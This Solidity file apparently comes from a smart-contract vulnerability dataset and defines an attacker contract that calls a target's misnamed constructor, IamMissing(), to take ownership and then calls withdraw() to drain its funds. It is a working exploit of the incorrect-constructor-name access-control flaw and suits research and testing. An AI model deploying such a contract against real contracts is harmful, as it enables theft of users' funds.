pragma solidity ^0.4.24;
import "../dataset/access_control/incorrect_constructor_name1.sol";

contract MissingAttacker {
    Missing public target;

    constructor(address _target) public {
        target = Missing(_target);
    }

    function attack() public {
        require(address(target).call(bytes4(keccak256("IamMissing()"))));
        target.withdraw();
    }

    function () external payable {}
}
